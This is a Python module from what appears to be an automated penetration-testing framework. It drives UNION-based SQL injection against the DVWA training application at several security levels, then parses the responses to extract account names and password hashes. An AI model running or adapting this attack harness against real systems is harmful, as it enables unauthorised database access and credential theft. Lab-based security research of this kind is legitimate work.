"""SQLi Union-based injection agent with real HTTP execution."""

from __future__ import annotations

from foundation.discovery import open_method_session, close_method_session, method_probe_reuse

import logging
import re
from typing import Any

from agents.agent_telemetry import exploit_event, probe_event
from foundation.http_client import http_accounted
from agents.state_utils import agent_visit_gate, candidate_payloads_for_stage, make_update, merge_probe_observations, normalize_security_level, previously_executed_exploit_payloads, visit_block_update
from core.state import ExploitationState, MODULE_TO_KG_NODE
from foundation.session_manager import DVWASession
from foundation.verifier import Verifier

logger = logging.getLogger(__name__)

AGENT_ID = "sqli_union"
MODULE_PATH = "/vulnerabilities/sqli/"
SESSION_INPUT_PATH = "/vulnerabilities/sqli/session-input.php"
HIGH_RESULT_PATH = "/vulnerabilities/sqli/"
_PROBE_OBSERVATION_KEY = "union_select_possible"

# Structural signals: page contains result table columns
_STRUCTURAL_SIGNALS = ["First name", "Surname"]
# Content signals: extracted credential data present
_CONTENT_SIGNALS = ["admin", "password", "gordonb", "pablo", "smithy"]
_SIGNALS = _STRUCTURAL_SIGNALS + _CONTENT_SIGNALS


def _request_high_via_session(session: DVWASession, payload: str):
    """Store a high-level payload, then reload the page that renders results."""
    submitted = session.post(SESSION_INPUT_PATH, data={"id": payload})
    if submitted.status_code != 200:
        return submitted
    return session.get(HIGH_RESULT_PATH)


def _request(session: DVWASession, security_level: str, payload: str):
    """Submit a SQLi form using the method exposed by the DVWA level."""
    request_data = {"id": payload, "Submit": "Submit"}
    if security_level == "medium":
        return session.post(MODULE_PATH, data=request_data)
    if security_level == "high":
        return _request_high_via_session(session, payload)
    return session.get(MODULE_PATH, params=request_data)


@http_accounted(role="detection_control", method=AGENT_ID)
def _probe_preconditions(
    session: DVWASession,
    payloads: list[str],
    already_tried: set[str],
    security_level: str = "low",
) -> tuple[bool, list[str], dict[str, bool], list[dict]]:
    """Send probe payloads to detect if UNION SELECT is possible.

    Returns (precondition_met, tried_payloads, observations, telemetry_events).
    """
    observations: dict[str, bool] = {}
    tried: list[str] = []
    events: list[dict] = []
    verifier = Verifier()
    sent_any = False

    for payload in payloads:
        if payload in already_tried:
            continue
        sent_any = True
        tried.append(payload)
        try:
            resp = _request(session, security_level, payload)
            events.append(probe_event(AGENT_ID, payload, resp.status_code, False, response=resp))
            result = verifier.contains_any(resp.text, _SIGNALS)
            if resp.status_code == 200 and result.ok:
                events[-1]["payload"].update(signal_detected=True, verification_status="prerequisite_signal", verification_reason="probe_signal")
                observations[_PROBE_OBSERVATION_KEY] = True
                return True, tried, observations, events
        except Exception as exc:
            logger.warning("[%s] PROBE request failed: %s", AGENT_ID, exc)
            events.append(probe_event(AGENT_ID, payload, None, False))

    if not sent_any:
        # Don't overwrite prior observation if we didn't send any requests
        return False, tried, {}, events
    observations[_PROBE_OBSERVATION_KEY] = False
    return False, tried, observations, events


@http_accounted(phase="method", role="candidate", method=AGENT_ID)
def _attempt_exploit(
    session: DVWASession,
    payloads: list[str],
    already_tried: set[str],
    security_level: str = "low",
) -> tuple[list[str], list[str], list[dict]]:
    """Try exploit payloads. Returns (tried, confirmed_vulns, events)."""
    tried: list[str] = []
    events: list[dict] = []
    confirmed: list[str] = []

    verifier = Verifier()

    for payload in payloads:
        if payload in already_tried:
            continue
        tried.append(payload)
        try:
            resp = _request(session, security_level, payload)
            events.append(exploit_event(AGENT_ID, payload, resp.status_code, True, response=resp))
            # ``success`` above is HTTP completion, not a SQL signal. Only the
            # recognized full/partial branches below set ``signal_detected``.
            events[-1]["payload"]["signal_detected"] = False
            if resp.status_code == 200:
                body = resp.text.lower()
                # Full exploit: credentials appear in response
                # Medium uses level-scoped UNION variants that cover the
                # filtered column-count and LIMIT forms; the evidence gate
                # remains identical for every security level.
                data = re.sub(r"<[^>]*>", " ", body)
                if verifier.regex_match(data, [
                    r"first name\s*:\s*(?:admin|gordonb|pablo|smithy|1337)\s+surname\s*:\s*(?:[a-f0-9]{32}|password)\b",
                ]).ok:
                    events[-1]["payload"].update(signal_detected=True, verification_status="confirmed", verification_reason="verified_account_extraction")
                    events[-1]["payload"]["credentials"] = [
                        {"username": match.group(1), "password": match.group(2),
                         "representation": "password_hash" if len(match.group(2)) == 32 else "plaintext"}
                        for match in re.finditer(r"first name\s*:\s*(admin|gordonb|pablo|smithy|1337)\s+surname\s*:\s*([a-f0-9]{32}|password)\b", data)
                    ]

                    confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                    break
                # Partial: page renders with data but no clear credential extraction
                if "first name" in body or "surname" in body:
                    events[-1]["payload"].update(signal_detected=True, verification_status="partial", verification_reason="partial_union_data")

        except Exception as exc:
            logger.warning("[%s] EXPLOIT request failed: %s", AGENT_ID, exc)
            events.append(exploit_event(AGENT_ID, payload, None, False))

    return tried, confirmed, events

def sqli_union_agent(state: ExploitationState) -> dict[str, Any]:
    """Execute validated candidates in the measured session and retain verifier evidence."""
    target_url = state.get("target_url", "")
    security_level = normalize_security_level(state.get("security_level"))

    if not target_url:
        return make_update(state=state, module_name=AGENT_ID, tried_payloads=[])
    visit_gate = agent_visit_gate(state, AGENT_ID)
    if not visit_gate["allow"]:
        return visit_block_update(state, AGENT_ID, stop=visit_gate["stop"], gate=visit_gate["gate"])

    session = None
    try:
        session = open_method_session(state, AGENT_ID)

        confirmed_vulns: list[str] = []
        achieved_outcomes: list[str] = []

        telemetry_events: list[dict[str, Any]] = []
        all_tried: list[str] = []
        observations: dict[str, bool] = {}

        probe_update, reuse_events = method_probe_reuse(state, AGENT_ID)
        telemetry_events.extend(reuse_events)

        all_exploit = candidate_payloads_for_stage(state, AGENT_ID, security_level, "exploit")
        exploit_done = previously_executed_exploit_payloads(
            state, AGENT_ID, state.get("selected_visit_id"))

        tried, confirmed, exploit_events = _attempt_exploit(
            session, all_exploit, exploit_done, security_level
        )
        all_tried.extend(tried)
        telemetry_events.extend(exploit_events)

        confirmed_vulns.extend(confirmed)
        # UNION confirmation requires visible account-like data in the response,
        # so this is evidence for the enabling outcome as well as the method node.
        if confirmed_vulns:
            achieved_outcomes.append("credentials_extracted")


        update = make_update(
            state=state, module_name=AGENT_ID,
            tried_payloads=all_tried,
            confirmed_vulns=confirmed_vulns or None,
            achieved_outcomes=achieved_outcomes or None,
            telemetry_events=telemetry_events,
        )
        merge_probe_observations(update, probe_update, state, observations)
        return update
    except Exception as exc:
        logger.warning("[%s] Session or execution failed: %s", AGENT_ID, exc)
        return make_update(
            state=state, module_name=AGENT_ID, tried_payloads=[],
            failure_agents=[AGENT_ID],
            execution_error=exc,
        )
    finally:
        if session is not None:
            close_method_session(state, AGENT_ID, session)
